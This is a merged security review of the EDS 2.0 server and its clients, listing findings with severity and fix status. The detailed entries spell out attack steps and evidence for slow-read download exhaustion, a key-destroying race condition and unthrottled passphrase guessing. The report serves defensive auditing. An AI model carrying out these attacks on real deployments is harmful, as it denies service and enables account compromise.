# EDS 2.0 security review: merged findings

Date: 2026-11-30. Branch feature/refactor. Merged from seven independent review reports in `.claude/scratch/review/` (authz, crypto, http, data, rune, ops, blackbox). The reproductions (PoCs, logs) named under "Found by" live in `.claude/scratch/review/` of the computer which ran the review: they are not in git, and they go when the round is closed.

## Method

Seven independent reviewers each attacked EDS 2.0 from a position (anonymous network client, low-privilege Member, Member of another Circle, Circle versus System Administrator, a stone or database user on the peers channel, hostile content in a browser, a local user or someone with the disk, logs or container) with the brief in `BRIEF.md`. Every finding was proved by reproduction on a throwaway stone (H2, and PostgreSQL 18 with two stones for the data review) with PoCs kept in the per-area folders; a finding only from reading is marked SUSPECTED and says what would confirm it. About 25,000 requests were sent by the blackbox fuzzer alone, 2178 more by the HTTP fuzzer. This file merges the 83 original findings into 67, one per underlying issue, with the highest justified severity (changes explained in each finding), CONFIRMED if any report confirmed it, and the original ids and PoC folders in `Found by`. Findings which need different fixes were kept apart even when related. I read the code in four places only, to settle disagreements between the reports (the download token default, the content-response headers, the null `pageSize`, the same-passphrase rule); all other `Where` references are quoted from the reports as written. All findings start Open except the one the owner decided (ACCESS-4, By design), which was then fixed in the way the owner chose (a one-time claim code).

### Not covered (merged from the reports)

- Client side: Rune and Tolk were covered only by RUNE and OPS; the full click flow with real end-to-end chambers (keys, vault, recovery key), a real run of the logout and session-expiry cleanup, WebRTC calls (signalling, ICE/SDP, TURN, media permissions), Firefox and Safari, the installed PWA, browser notifications, Tolk chamber (E2E) cryptography and the TOFU key store (`device-*.bin`), calendar import parsing, QR code rendering, Windows and macOS behaviour of Tolk, terminals other than xterm-like.
- Cryptography beyond reading: moving ciphertext between rows, swapping public keys and replaying session rows (reasoned from the AAD, not attempted, except CRYPTO-4), heap, core and swap contents, nonce counts over a long soak, the Rune/Tolk use of vault, chamber keys and name keys (only their storage was read).
- Locked stone: a locked stone with accounts (H2 in memory loses the MasterKey row on restart, so the PostgreSQL case of CRYPTO-2 is SUSPECTED) and a real MasterKey source over https; MasterKey rotation and `file:`/`https:` fetch with real credentials (only that STANDARD members and a second ADMIN get 401).
- Peers channel and multi-stone: beyond the seal and the assembly step (key derivation, AAD with sender, sequence and age checks were read; messages of the SocketHub access/announce bodies not attacked), a compromised stone on the same database, disk and database dump analysis, rotation job internals, removeTrustee racing the rotation start (DATA-1 variant by reading only).
- Data: real backup and restore (older dump with a newer MasterKey version, sequences after restore), major upgrade path (SchemaMigrations has no migrations yet), feature entries (`about_id` has no foreign key: dangling references not examined), FeatureManager races, status tables (`eds_status_keys`), data type deletion races, sessions-per-Member limit races, very large objects (hundreds of MB), the 250 GiB ceiling under concurrent writers, 2^31 identity exhaustion (not run), PostgreSQL-specific locking, pool size and statement timeouts (the H2 test stone was used for HTTP).
- HTTP and operations: HTTP/2 attacks (rapid reset, CONTINUATION flood, HPACK), request smuggling behind a real proxy, TLS cipher suites by scanner, OCSP and certificate rotation without restart, the real container image (ulimit, proxy, SELinux relabel; no container was built or run), `eds.sh build`, `fitnesse`, `sbom` functions, known-CVE status of Maven, npm and Go dependencies (offline, no scanner), the npm advisories and the Node distribution Quinoa downloads at build time, long-duration limits (3600 s stream transaction timeout, 30 minute idle timeout, token and invitation expiry were read, not waited out), loads longer than a few seconds.
- Authorization: the sanity query without a Circle id (a Circle administrator may also see failed objects of Circles where he only has READ: reading only), deletion of Circles and last-administrator cases on the shared test Circles, the to-do part of the calendar, and the Circle-key CAS (`keyVersion`) of `PUT /circles/{id}` with `circleKey` (no version check; only a Circle administrator can use it).

## Summary

| Severity | Open | Fixed | By design | Not an issue | Total |
|---|---|---|---|---|---|
| Critical | 0 | 0 | 0 | 0 | 0 |
| High | 0 | 2 | 0 | 0 | 2 |
| Medium | 16 | 5 | 0 | 0 | 21 |
| Low | 16 | 16 | 0 | 0 | 32 |
| Info | 10 | 3 | 1 | 0 | 14 |
| **Total** | 42 | 26 | 1 | 0 | 69 |

## Overview

| ID | Severity | Status | Title | Where |
|---|---|---|---|---|
| AVAIL-1 | High | Fixed (95e790fe) | Any Member can starve the whole stone with slow-reading downloads (DB pool and workers held by streaming) | GET /api/v1/data/{id}/content (DataService.downloadContent/content, eds-core/.../services/DataService.java:187... |
| DATA-1 | High | Fixed (4b9cc97a) | A stale CircleEntity is written back after the row lock: a rotation racing a rename, a rotate request or a Trustee removal destroys the Circle's external key; the Members of the Circle then get "Tag mismatch" from fetchCircles for ALL their Circles | eds-core/.../managers/ProcessCircleManager.java:226-244 (updateCircle: `dao.find` without lock, then `dao.save... |
| AUTH-1 | Medium | Fixed (703ce1c1) | Brute-force lock is off by default (eds.auth.max.failed.attempts = 0) | eds-core/.../enums/StandardSetting.java:50 (`AUTH_MAX_FAILED_ATTEMPTS`, "0" |
| AUTH-2 | Medium | Open | With the lock enabled, anyone can lock out any account, including the System Administrator | eds-core/.../model/CommonDao.java:822-848 (beginAttempt), AbstractManager.checkPassphrase (counts also for a l... |
| AUTH-3 | Medium | Open | Unauthenticated oracle for account names, pending invitations and Circle membership (a request with a circleId answers before the passphrase is checked) | eds-core/.../managers/AuthAttempts.java:100-108 (findAccount), model/CommonDao.java:675-688 (findMemberByNameA... |
| AUTH-4 | Medium | Open | A Session alone suffices for operations which create durable access or destroy data (createMember with ADMIN role, inviteMember, alterMember, settings, Circle delete, rotation) | ProcessMemberManager.java:requirePassphraseFor (~395-420 |
| AUTH-5 | Medium | Fixed (b4007a18) | An invitation can be accepted by many parallel requests; the last writer wins the account | ProcessMemberManager.java:processInvitation (~790-880): `findMemberByName`, `invitationMatches`, then `setInvi... |
| AUTH-6 | Medium | Open | A pending invitation outlives the rights of the one who issued it | ProcessMemberManager.java `inviteMember` (grant stored ~232-245 with `trustLevel` and the inviter's sealed Cir... |
| AUTH-7 | Medium | Open | Any Member can mint accounts without the System Administrator (open registration), including accepting their own invitation | ProcessMemberManager.inviteMember (~205-250), ProcessCircleManager.perform (anyone may create a Circle and bec... |
| AUTH-8 | Medium | Open (partly fixed in b4007a18) | Dummy PBKDF2 for an unknown name uses the current iteration setting, not the account's: timing oracle for names after a change of eds.crypto.pbe.iterations | AbstractManager.java:523-525 (spendThePassphraseCost: `settings.getPasswordIterations()`), :511-514 (unknownAc... |
| ACCESS-1 | Medium | Open | Any ADMIN-role account (not only the first) can delete any Circle and any Member and change all settings; the rule for deleting a Circle contradicts its Javadoc | ProcessCircleManager.java:76, 93-95 (`hasAdminRights()` true for every `MemberRole.ADMIN`), `deleteCircle` :32... |
| ACCESS-2 | Medium | Open | A Circle administrator can force any existing Member into a Circle without consent and chooses that Member's Circle secret | ProcessMemberManager.java:239-241 (`inviteMember` for a name with an account calls `addToCircle` at once), :33... |
| CRYPTO-1 | Medium | Open | The "128 bit" entropy estimator accepts natural-language and keyboard-pattern passphrases (and MasterKey secrets) of 20-45 bits | eds-core/.../jce/EntropyVerifier.java (class comment admits it: "A passphrase of common words not on the block... |
| CRYPTO-2 | Medium | Open | POST /masterKey reads its source URL before any passphrase check while the stone is locked or unclaimed: blind SSRF, timing oracle, and a block of the unlock path | eds-core/.../managers/MasterKeyManager.java:perform (~145-165, locked branch `readSecretWhileLocked`), `readRa... |
| CRYPTO-3 | Medium | Open | The MasterKey is not stretched and its key check value sits in the database: offline guess oracle for a weak MasterKey source | eds-core/.../jce/MasterKey.java:176-195 (derive: HKDF-SHA512, fixed salt "eds/masterkey", KCV = expand label "... |
| AVAIL-2 | Medium | Open | Anonymous flood of wrong-passphrase logins exhausts the PBKDF2 places: legitimate logins fail with 503 (SERVICE_BUSY) | jce/PassphraseLimit.java (places = half the processors, waiters wake with signalAll, 2000 ms wait then SERVICE... |
| AVAIL-3 | Medium | Open | Pre-authentication WebSocket slots (256 global) can be held by anonymous clients, refusing real users | eds-core/.../socket/SocketHub.java:279-292 (MAX_WAITING_FOR_AUTH=256, AUTH_TIMEOUT_SECONDS=10) |
| INPUT-1 | Medium | Fixed (b4007a18) | Names are not validated or normalised: account names accept look-alikes, zero-width, bidi, NBSP, NUL, lone surrogates, NFC/NFD variants and even an empty name; Circle, object and entry names accept control and bidi characters | eds-api/.../requests/AbstractRequest.java:109-111, 311-318 (non-empty check uses `Character.isWhitespace` |
| PEER-1 | Medium | Open | Sealed-message assembly on the peers channel is O(n) per piece and unbounded across senders: any database user can stall the channel of all stones for minutes and fill memory | eds-core/.../peers/Peers.java:392-420 (`assemble`: `partials.values().removeIf(...)` on every multi-piece noti... |
| PEER-2 | Medium | Open | A database user can hold the advisory locks of the claims and so stop all rotations (and the sanity check) on all stones | eds-core/.../peers/PostgresClaims.java:90-118 (`pg_try_advisory_lock(kind, id)`, kind = 0x45445352 ROTATION / ... |
| WEB-1 | Medium | Open | Decrypted staged files and paused downloads are not removed when the session ends by itself (expiry, 401, closed tab), only at an explicit logout | eds-quarkus/src/main/webui/src: session.ts:121-124 (`sessionEnded()` only clears the session and fires `eds-lo... |
| CLI-1 | Medium | Fixed (002936da) | Tolk shows remote text unsanitised: terminal escape injection in non-interactive output, OSC 8 hyperlinks and SGR styling in the TUI | eds-cli/internal/commands/env.go:94-105 (`say`, `note`, `fail` print remote text raw) |
| CLI-2 | Medium | Fixed (002936da) | Plain `http://` stone URLs to any host are accepted silently; the passphrase then crosses the network in clear | eds-cli/internal/commands/stones.go:25-45 (`normaliseURL` accepts `http` for every host) |
| AUTH-9 | Low | Open | Pending invitations reserve a name for 7 days, are unlimited, and block the System Administrator | ProcessMemberManager.java:231-243, 278-305 (`invitedAccount` stores a Member row per pending invitation |
| ACCESS-3 | Low | Open | Every Member sees every account, including pending invitations, the first administrator and who must still change the passphrase | eds-core/.../managers/FetchMemberManager.java:perform (~70-95, branch without `memberId`): returns every accou... |
| ACCESS-4 | Low | Fixed (04298471) | A fresh stone is claimed by the first request that carries credentials, and that account becomes the System Administrator | AbstractManager.claimStone / verifyAccountHere |
| ACCESS-5 | Low | Fixed (b4007a18) | A Member can inject "files changed" notifications into any Circle whose id he knows | eds-core/.../ShareBean.java `circlesOf` (~380-395) and `processData` (~300-320): collects `request.getCircleId... |
| CRYPTO-4 | Low | Open | The sealed author of a feature entry is not bound to the entry | managers/EntrySeals.java:sealAuthor/tryOpenAuthor (AAD = `eds/entry/author\|` + circleId only) |
| CRYPTO-5 | Low | Open | One MasterKey wrap key with random 96-bit nonces for everything, and no way to rotate the MasterKey | Crypto.java:sealWithMasterKey (random nonce, one AES-256-GCM key), MasterKey.java (`version` stored and in the... |
| AVAIL-4 | Low | Fixed (703ce1c1), with gaps | No read/idle timeout and no connection cap: slow-request (slowloris) connections stay open indefinitely | eds-quarkus/src/main/resources/application.properties (no quarkus.http.idle-timeout, read-timeout, quarkus.htt... |
| AVAIL-5 | Low | Fixed (703ce1c1) | Unauthenticated requests may carry a credential of up to the body limit (about 16 MiB) | eds-api/.../requests/Authentication.java:validate (`checkNotNullOrEmpty` only), Crypto.generateSecretChars (a ... |
| AVAIL-6 | Low | Fixed (703ce1c1) | No limit on the number of entries in `secrets` (10,000 accepted, duplicates accepted) | eds-core/.../managers/ProcessTrusteeManager.java:193-217 (`PUT /circles/{id}/secrets`) |
| INPUT-2 | Low | Fixed (703ce1c1) | Settings are not validated: session and invitation values break every login or make Sessions endless; PBKDF2 iterations may be 1000 to 999,999,999 | managers/SettingManager.java:checkAllowedValues (:193-247 |
| INPUT-3 | Low | Fixed (703ce1c1) | Unhandled errors return raw exception text (SQL statement, NullPointerException message); a null pageSize gives a 500 | eds-core/.../services/CommonService.java:175-178, 187 (`catch (RuntimeException e)` -> `new EDSResponse(Return... |
| INPUT-4 | Low | Open | Circle names are an existence oracle across the stone | eds-core/.../managers/ProcessCircleManager.java:285 (name conflict answer on create and rename) |
| INPUT-5 | Low | Fixed (703ce1c1) | API (JSON) responses carry no Cache-Control or X-Content-Type-Options; only the PWA paths and the content endpoint get security headers | application.properties:96-104 (filters `pwa` matching `/(?!api/\|q/).*`, `fresh`, `kept`) |
| INPUT-6 | Low | Open (partly fixed in b4007a18) | A Member's `publicKey` is stored unvalidated | eds-core/.../managers/ProcessMemberManager.java:639, 840 (`setMemberKey(request.getPublicKey())`) |
| INPUT-7 | Low | Fixed (b4007a18) | Documented rule "the new account name is not `admin`" is not implemented | ProcessMemberManager.updateOwnAccountName (~585): only checks that the name is free |
| DATA-2 | Low | Fixed (b4007a18) | A Circle can be left without any Administrator (the last Administrator may remove or demote themselves) | ProcessTrusteeManager.java:~300-318 (removeTrustee refuses only when the Circle has at most one Trustee of any... |
| DATA-3 | Low | Fixed (f9ed7aa8) | Roles, trust levels and settings are not authenticated in the database: a user with write access promotes themselves without any key | eds-core/src/main/resources/META-INF/eds-schema.sql (eds_trustees.trust_level, eds_members.member_role, eds_se... |
| DATA-4 | Low | Open (partly fixed in b4007a18) | Concurrent change of one object ends in a 500 (deadlock, stale row or foreign key violation) instead of a clean refusal | ProcessDataManager.java:~190-210 (moveData: delete of the old metadata after the copy |
| WEB-2 | Low | Open | Calendar export and re-export pass a peer's unknown iCalendar lines through unchanged (ATTACH, URL, VALARM with ACTION) | eds-quarkus/src/main/webui/src/features/calendar.ts:344-366 (parseEvent puts every unknown line, including nes... |
| WEB-3 | Low | Open | Session token (and the status keys of other stones) in web storage, readable by any script of the origin | session.ts:20-33 (`sessionStorage['eds.session']` = token, account name, member ID, in clear) |
| WEB-4 | Low | Open | CSP allows `connect-src https:` and has no Trusted Types or COOP, so a future XSS could exfiltrate everything | eds-quarkus/src/main/resources/application.properties:96-104 (CSP header) |
| CLI-3 | Low | Fixed (002936da) | The file name chosen by the server is the local file name; no control, Windows or special-name filtering | eds-cli/internal/service/rune.go:112 (`LocalName` replaces only `/`, `\`, NUL, and "", ".", "..") |
| CLI-4 | Low | Fixed (002936da) | Invitation link (token and chamber secret) is taken as a command-line argument | eds-cli/internal/commands/account.go:168-250 (`tolk accept <link>`) |
| CLI-5 | Low | Fixed (002936da) | Container passphrase has no strength rule, and TOLK_KDF_ITERATIONS lowers the KDF cost in the release binary | eds-cli/internal/commands/container.go:17-21, 52-55 (only "not empty") |
| OPS-1 | Low | Fixed (703ce1c1) | Plain HTTP stays enabled by default even when a TLS certificate is configured; no HSTS; redirect mode follows the Host header | eds-quarkus/src/main/resources/application.properties: `quarkus.http.insecure-requests=${EDS_INSECURE_REQUESTS... |
| OPS-2 | Low | Open | eds.sh and container-store.sh do not check the ownership or mode of what they use in /tmp | accessories/podman/container-store.sh:21-23 (`${XDG_RUNTIME_DIR:-/tmp}/eds-containers-<uid>`, `mkdir -p`, no c... |
| OPS-3 | Low | Open | eds.sh creates the logs directory and log files readable by other users; eds.env mode is neither set nor checked | eds.sh:821 (`mkdir -p "${logsDir}"` without umask |
| OPS-4 | Low | Open | Container hardening is minimal (default capabilities, writable root file system, writable jar, unpinned base image, no process-level flags) | accessories/podman/Containerfile:44-47 (`chown -R eds:eds /app` makes the jar writable by the app user), :20 (... |
| OPS-5 | Low | Open | Supply chain gaps: no Go vulnerability scan, no Maven wrapper checksum, unverified Node download, CI actions not pinned | .github/workflows/build.yml (actions by mutable tag `@v4`, `@v0`, `@v6` |
| OPS-6 | Low | Open | Failed logins, locks and busy answers leave no audit trail | services/CommonService.java:runRequest (a refused login is `INFO ... completed in N ms`, no name, no result), ... |
| CRYPTO-6 | Info | Open | Secrets are not wiped from the heap | jce/Crypto.java:derivePasswordKey (PBEKeySpec not cleared |
| CRYPTO-7 | Info | Open | Key derivation details deviate from common practice | Crypto.java:generateSecretChars (each byte cast to a char: bytes at or above 0x80 become U+FF80..U+FFFF, which... |
| CRYPTO-8 | Info | By design | What the database shows without the MasterKey: names and exact sizes in clear | eds-core/src/main/resources/META-INF/eds-schema.sql: eds_metadata.name/name_lower (clear except in "chambers")... |
| CRYPTO-9 | Info | Open | Download token is a bearer secret in the URL query, valid 60 minutes by default | managers/MediaManager.java:downloadToken/openDownloadToken, services/DataService (GET /data/{id}/content?token... |
| INPUT-8 | Info | Open | Display names can copy another Member's name | ProcessMemberManager.applyDisplayName, AbstractRequest.checkValidDisplayName (not unique by decision) |
| INPUT-9 | Info | Fixed (b4007a18) | Adding a pending-invitation account as Trustee (or Circle administrator) ends in HTTP 500 with an internal message | ProcessTrusteeManager.addTrustee (`dao.find(MemberEntity.class, memberId)` accepts the marker row of an invita... |
| INPUT-10 | Info | Open | Unauthenticated disclosure of version, database engine, persistence and storage ceiling; full OpenAPI document exposed | POST /api/v1/version (VersionService.java), GET /api/v1/openapi.json (EDSOpenApiFilter, 525 KB) |
| INPUT-11 | Info | Fixed (703ce1c1) | Default eds.cors.value is http://localhost | setting eds.cors.value (default "http://localhost") |
| INPUT-12 | Info | Open | Assorted API behaviour which differs from the documentation | various: MemberService invalidate, ProcessMemberManager, entry update, OpenAPI texts |
| DATA-5 | Info | Open | Integer identities (eds_sessions.id and all others) are 32 bit | eds-schema.sql (`INTEGER GENERATED BY DEFAULT AS IDENTITY` for every table |
| DATA-6 | Low | Open (pinned) | Data encrypted just as a rotation starts: the Trustee is unwrapped before the Circle lock, so the content may be sealed under a secret which is being replaced | managers/MediaManager.java, managers/ProcessDataManager.java (unwrap of the Trustee before the lock of the Circle) |
| DATA-7 | Low | Fixed (0ad136d8) | A download prepared just before a rotation of the Circle Secret ends answers 500 with an error id instead of succeeding | stream/ContentStreamer.java (the check at the start of the stream), services/DataService.java (content, streamOf) |
| WEB-5 | Info | Open | `acc` of a location entry is not validated as a number | features/location.ts:25-29 (isPosition checks lat, lon, at, not acc or note types), :41-43 (geoLink puts `acc`... |
| CLI-6 | Info | Open (partly fixed in 002936da) | Tolk agent has no peer check; same-user processes get sessions and E2E account keys | eds-cli/internal/agent/agent.go:134-198 (ops `session`, `secrets`, `load`), socket.go (directory 0700 and owne... |
| CLI-7 | Info | Fixed (002936da) | Downloads in Tolk are unbounded and follow the server blindly (disk fill, symlink through partial-file side files) | eds-cli/internal/client/client.go:50 (`Content: &http.Client{}` without limit), commands/transfer.go:484-520 (... |
| OPS-7 | Info | Open | Documentation versus reality | RUNNING.md:1385-1388 ("Passphrases are never taken from a flag or another environment variable": true for pass... |

## Mapping (original id to new id)

The original ids (AUTHZ, CRYPTO, HTTP, DATA, RUNE, OPS, BLACKBOX) are those of the seven reports; the new ids (AUTH, ACCESS, CRYPTO, AVAIL, INPUT, DATA, PEER, WEB, CLI, OPS) are used everywhere else in this file, so `CRYPTO-7`, `DATA-2` and `OPS-3` mean different things in the `Found by` lines and Mapping (original) and in the Overview and Details (new). "(part)" means the original finding also contains an issue that is another finding.

| Original | New |
|---|---|
| AUTHZ-1 | AUTH-6 |
| AUTHZ-2 | AUTH-7 |
| AUTHZ-3 | ACCESS-5 |
| AUTHZ-4 | INPUT-7 |
| AUTHZ-5 | ACCESS-3 |
| AUTHZ-6 | AUTH-4, ACCESS-1 (part) |
| AUTHZ-7 | INPUT-8 |
| AUTHZ-8 | INPUT-9 |
| AUTHZ-9 | ACCESS-4 |
| AUTHZ-10 | AUTH-1 |
| CRYPTO-1 | AUTH-3 |
| CRYPTO-2 | AUTH-8 |
| CRYPTO-3 | CRYPTO-1 |
| CRYPTO-4 | CRYPTO-3 |
| CRYPTO-5 | AUTH-1 |
| CRYPTO-6 | AUTH-2, ACCESS-3 (part) |
| CRYPTO-7 | AVAIL-2 |
| CRYPTO-8 | AUTH-4 |
| CRYPTO-9 | AUTH-5 |
| CRYPTO-10 | INPUT-2, INPUT-3 (part) |
| CRYPTO-11 | INPUT-2 |
| CRYPTO-12 | INPUT-1 |
| CRYPTO-13 | CRYPTO-4 |
| CRYPTO-14 | CRYPTO-2 |
| CRYPTO-15 | OPS-6 |
| CRYPTO-16 | CRYPTO-5 |
| CRYPTO-17 | AVAIL-5 |
| CRYPTO-18 | CRYPTO-9 |
| CRYPTO-19 | OPS-4 (part), CRYPTO-6 |
| CRYPTO-20 | CRYPTO-7 |
| CRYPTO-21 | CRYPTO-2 (part), ACCESS-4 |
| CRYPTO-22 | CRYPTO-8 |
| HTTP-1 | AVAIL-1 |
| HTTP-2 | AVAIL-2 |
| HTTP-3 | CRYPTO-2 |
| HTTP-4 | AVAIL-4 |
| HTTP-5 | AVAIL-3 |
| HTTP-6 | AUTH-1 |
| HTTP-7 | OPS-1 |
| HTTP-8 | INPUT-1 |
| HTTP-9 | INPUT-10 |
| HTTP-10 | INPUT-5 |
| HTTP-11 | INPUT-11 |
| DATA-1 | DATA-1 |
| DATA-2 | PEER-1 |
| DATA-3 | DATA-2 |
| DATA-4 | PEER-2 |
| DATA-5 | DATA-3 |
| DATA-6 | DATA-4 |
| DATA-7 | DATA-5 |
| RUNE-1 | WEB-2 |
| RUNE-2 | WEB-1 |
| RUNE-3 | WEB-3 |
| RUNE-4 | WEB-4 |
| RUNE-5 | INPUT-5 |
| RUNE-6 | WEB-5 |
| OPS-1 | CLI-1 |
| OPS-2 | CLI-1 |
| OPS-3 | CLI-3 |
| OPS-4 | CLI-2 |
| OPS-5 | CLI-4 |
| OPS-6 | CLI-5 |
| OPS-7 | OPS-2 |
| OPS-8 | OPS-3 |
| OPS-9 | OPS-4 |
| OPS-10 | OPS-5 |
| OPS-11 | CLI-6 |
| OPS-12 | CLI-7 |
| OPS-13 | OPS-7 |
| BLACKBOX-1 | AUTH-5 |
| BLACKBOX-2 | AUTH-1 (part), AVAIL-2 |
| BLACKBOX-3 | AUTH-2 |
| BLACKBOX-4 | ACCESS-2 |
| BLACKBOX-5 | INPUT-1 |
| BLACKBOX-6 | AUTH-9 |
| BLACKBOX-7 | ACCESS-1 |
| BLACKBOX-8 | INPUT-2 (part), INPUT-3 |
| BLACKBOX-9 | INPUT-4 |
| BLACKBOX-10 | AVAIL-6 |
| BLACKBOX-11 | ACCESS-4 |
| BLACKBOX-12 | INPUT-5 (part), WEB-4 (part) |
| BLACKBOX-13 | INPUT-1 (part), INPUT-6 |
| BLACKBOX-14 | CRYPTO-9 (part), INPUT-12 |

## Details

### AVAIL-1: Any Member can starve the whole stone with slow-reading downloads (DB pool and workers held by streaming)

- Severity: High
- Status: Fixed (95e790fe): concurrent downloads are limited per stone (`eds.stream.max.downloads`, 16) and per Member (`eds.stream.max.downloads.per.member`, 6) with a clean SERVICE_BUSY refusal, a download the client does not read is ended after `eds.stream.write.timeout.seconds` (60), and the pool is 30 (`EDS_DB_POOL_SIZE`). The download keeps its one transaction: it reads all batches in one snapshot, as a rotation re-encrypts in place under an unchanged header (`PLAN.md`, Streaming and Transactions; `RUNNING.md`). A test with 100 sockets which read nothing fails on the old code (594) and passes.
- Confirmation: CONFIRMED (PoC)
- Found by: HTTP-1; PoC folders: `.claude/scratch/review/http/`
- Severity note: Single report.
- Where: GET /api/v1/data/{id}/content (DataService.downloadContent/content, eds-core/.../services/DataService.java:187-300; ContentStreamer via shareBean.streamContent); pool size not configured in eds-quarkus/src/main/resources/application.properties (Agroal default); `eds.stream.transaction.timeout.seconds=3600`; no write timeout
- Attacker position: Authenticated low-privilege Member (READ on one Circle is enough); also the holder of a download token.
- Attack: Log in, find a ~30 MB content, open N TCP connections, send `GET /api/v1/data/<id>/content` with the Bearer session, read nothing (small SO_RCVBUF). Each streaming response keeps a JDBC connection and a worker thread while the socket is full; meanwhile an unrelated client calls login/fetchCircles.
- Evidence: `python3 http/slowdl.py 30` -> login 200 in 0.22 s. `slowdl.py 60` -> `login 200 5.0 s {"returnCode":594,"returnMessage":"Unable to acquire JDBC Connection [...` and `fetchCircles` the same; `/version` 5.0 s. 250 connections: version 7.1 s. Log: `Sorry, acquisition timeout!`, `DATABASE_ERROR`. Recovers once the attacker closes the sockets (otherwise up to the 3600 s transaction timeout).
- Impact: One account takes down login and every database-backed call for all users, from one host, with about 60 idle sockets and almost no bandwidth. `eds.session.max.per_member` does not limit it (one session suffices). Thresholds differ with a configured pool and PostgreSQL.
- Suggested fix: Do not hold a DB connection/transaction while writing to the client (read a batch, release, write); cap concurrent streams per Member and per stone (503/429); a write timeout on streaming responses (Vert.x idle/write timeout); size the pool and keep a reserve for non-streaming calls.

### DATA-1: A stale CircleEntity is written back after the row lock: a rotation racing a rename, a rotate request or a Trustee removal destroys the Circle's external key; the Members of the Circle then get "Tag mismatch" from fetchCircles for ALL their Circles

- Severity: High
- Status: Fixed (4b9cc97a): `lockCircle` and `findAndLockCircle` read the Circle anew under the lock, `CircleEntity` writes only changed columns (`@DynamicUpdate`); `updateCircle` now locks first. The removeTrustee variant was real too (confirmed by a test), and so was `alterSecrets`. Deterministic race tests for rename, rotate request and Trustee removal fail without the fix. No `@Version` (reasons in `PLAN.md`, "Locking and stale writes").
- Confirmation: CONFIRMED (PoC) for updateCircle and rotateCircle, and by a failing test for removeTrustee
- Found by: DATA-1; PoC folders: `.claude/scratch/review/data/`
- Severity note: Single report.
- Where: eds-core/.../managers/ProcessCircleManager.java:226-244 (updateCircle: `dao.find` without lock, then `dao.save(entity)`, whole row written), :297-312 (rotateCircle: `dao.find`, then `dao.lockCircle(entity)` which does not refresh, then `setRotateCircleKeyDue` + `save`); ProcessTrusteeManager.java:~307-320 (removeTrustee: `lockCircle(trustee.getCircle())` without refresh, then `setRotateCircleKeyDue` + `save`); CommonDao.java:359 (lockCircle = `entityManager.lock(PESSIMISTIC_WRITE)`, no reload of a managed entity); RotationManager.java:166-168 (start() writes a new `external_key` under the lock). Other paths (lockAndMarkCircles, alterTrustee, lockedOwnTrustee) refresh after the lock; these three miss it. CircleEntity has no @DynamicUpdate or version
- Attacker position: Authenticated Circle Administrator (deliberately), or any ordinary use: a Circle administrator who edits the Circle or presses rotate while a scheduled or removal-triggered rotation starts; the System Administrator can do the same.
- Attack: A rotateCircle (or updateCircle) request reads the Circle (external_key E1, sealed under K1), waits for the row lock held by the rotation's begin()/start(), then writes its stale snapshot over what start() stored (E2 under K2). The trustees now hold K2, the Circle's external_key is sealed under K1. `python3 data/repro_rotate.py dave` (Circle with 30 objects, 4 threads x 25 rotateCircle); `python3 data/repro_rename.py frank` (1 thread rotateCircle every 50 ms + 4 threads updateCircle avatar, 25 s).
- Evidence: After both: `fetchCircles` -> `591 Tag mismatch` (before: 200); log `RotationBean ... stopped: Tag mismatch` at `AbstractManager.openExternalKey` (RotationManager.start:167) on every later rotation (156 times in the churn run); `GET /circles/{id}` also 591. In `data/churn.py` alice (Admin) and bob (WRITE) of two Circles lost fetchCircles completely, carol (READ) did not. Data of the Circle still downloads (content keys intact).
- Impact: Permanent loss of the Circle's external key (the client-side Circle key of E2E.md, stored sealed, not recoverable) and a denial of service on the account of every ADMIN/WRITE Member: fetchCircles fails for the whole account, so they cannot list ANY of their Circles; the Circle can never be rotated again (key rotation after a Member leaves is the security control, so a removed Member keeps the old secret for good). A Circle administrator can do this to a Member on purpose.
- Suggested fix: After `lockCircle` always `dao.refresh(circle)` (read only the id before the lock), or make lockCircle refresh (`entityManager.refresh(circle, PESSIMISTIC_WRITE)`); add `@DynamicUpdate` or a `@Version` to CircleEntity; keep external_key out of the entity; add a test running updateCircle/rotateCircle/removeTrustee against a running rotation; make fetchCircles skip a Circle whose key cannot be opened instead of failing the whole call.

### AUTH-1: Brute-force lock is off by default (eds.auth.max.failed.attempts = 0)

- Severity: Medium (see note)
- Status: Fixed (703ce1c1): a bounded progressive delay per account name is on by default (`eds.auth.delay.*`); the hard lock stays off by default.
- Confirmation: CONFIRMED (PoC)
- Found by: AUTHZ-10, CRYPTO-5, HTTP-6, BLACKBOX-2 (partly); PoC folders: `.claude/scratch/review/authz/`, `.claude/scratch/review/crypto/`, `.claude/scratch/review/http/`, `.claude/scratch/review/blackbox/`
- Severity note: Reported Info (AUTHZ-10), Low (HTTP-6), Medium (CRYPTO-5). Kept Medium: with the weak-passphrase estimator (CRYPTO-1) and the account list readable by every Member (ACCESS-3) it is the realistic route in. The unlimited-guessing observation of BLACKBOX-2 is covered here; its login-flood part is AVAIL-2.
- Where: eds-core/.../enums/StandardSetting.java:50 (`AUTH_MAX_FAILED_ATTEMPTS`, "0"; `AUTH_CONCURRENT_PASSPHRASES` "0" = half the processors), Settings.java:258-259, AuthLimitBean, AbstractManager.checkPassphrase (`limited`); the Containerfile sets nothing
- Attacker position: Anonymous network client.
- Attack: Parallel or serial wrong-passphrase logins against a known account name; no lock, no delay beyond the PBKDF2 time (about 0.2 s per guess, about 40 guesses/s on a 16-core host with 8 places).
- Evidence: Fresh stone, `POST /settings` read: `'eds.auth.max.failed.attempts': '0'`. 10 serial wrong attempts on the admin account took 2.1 s, the correct passphrase still logged in (200). 90 parallel wrong guesses: all 401, max 2.06 s, no lockout, correct login right afterwards 200. 25 sequential wrong logins on `carol`, then the right one succeeded. PoCs: `crypto/lib.py`, `http/` (fuzz and login scripts), `blackbox/t5.py`.
- Impact: A stone run with defaults has no online guessing protection except PBKDF2 time and the PBKDF2 places; names are enumerable (AUTH-3, ACCESS-3). The documented choice not to lock is an account DoS trade-off (AUTH-2), so the right default is a backoff, not a hard lock.
- Suggested fix: Default to an enabled limit: progressive delay per account and source (no hard lock, see AUTH-2), or for example 10 failures per 15 minutes; say so in RUNNING.md; or refuse to go live without an explicit decision.

### AUTH-2: With the lock enabled, anyone can lock out any account, including the System Administrator

- Severity: Medium (see note)
- Status: Open
- Confirmation: CONFIRMED (PoC)
- Found by: CRYPTO-6, BLACKBOX-3; PoC folders: `.claude/scratch/review/crypto/`, `.claude/scratch/review/blackbox/`
- Severity note: Both Medium.
- Where: eds-core/.../model/CommonDao.java:822-848 (beginAttempt), AbstractManager.checkPassphrase (counts also for a locked account), AuthLimitBean (counts every attempt for the named account, no source component); SECURITY.md notes only that an administrator cannot end a lock
- Attacker position: Anonymous network client (name guessed, or read from the member list: `sysadmin firstAdministrator=true`).
